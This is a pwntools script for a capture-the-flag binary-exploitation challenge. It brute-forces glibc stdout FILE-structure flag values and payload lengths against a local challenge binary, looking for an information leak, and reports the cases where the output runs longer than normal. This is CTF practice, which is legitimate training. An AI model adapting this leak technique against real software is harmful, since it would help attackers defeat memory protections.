from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# Test all flag combinations and payload lengths from 8 to 40 bytes!

flags_to_test = [
    0xfbad1800,
    0xfbad2887,
    0xfbad1887,
    0xfbad8000,
    0xfbad2008,
    0xfbad0000,
    0xfbad0800,
]

found = []

for fl in flags_to_test:
    # Build base payload prefix: flags (4B) + 0 (4B)
    prefix = p32(fl) + p32(0)
    
    # Try different fill patterns for read_ptr, read_end, read_base, write_base
    # Option A: 8B read_ptr=0, 8B read_end=0, 8B read_base=0
    # Option B: partial fill
    
    # Let's test payloads of length N from 8 to 40:
    for length in range(8, 41):
        # build payload of exact length 'length'
        # e.g., fill with null bytes \x00
        p_data = (prefix + b"\x00" * 32)[:length]
        
        # ensure no whitespace in p_data
        has_ws = any(b in [0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20] for b in p_data)
        if has_ws:
            continue
            
        p = process([loader, '--library-path', libc_dir, elf.path], level='error')
        try:
            p.recvuntil(b": ", timeout=1)
            p.sendline(p_data)
            res = p.recv(timeout=1)
            if len(res) > 175:
                print(f"[+] FOUND LEAK! fl={hex(fl)} len={length} res_len={len(res)}")
                print("    Leak:", repr(res[175:220]))
                found.append((fl, length, res[175:]))
            elif len(res) > 0 and res != b"Set your custom message... Just to watch me bleed..\n\nRin's interaction: ":
                print(f"[+] DIFFERENT RES! fl={hex(fl)} len={length} res_len={len(res)}: {repr(res)}")
        except Exception as e:
            pass
        finally:
            p.close()

print(f"\nTotal leaks found: {len(found)}")
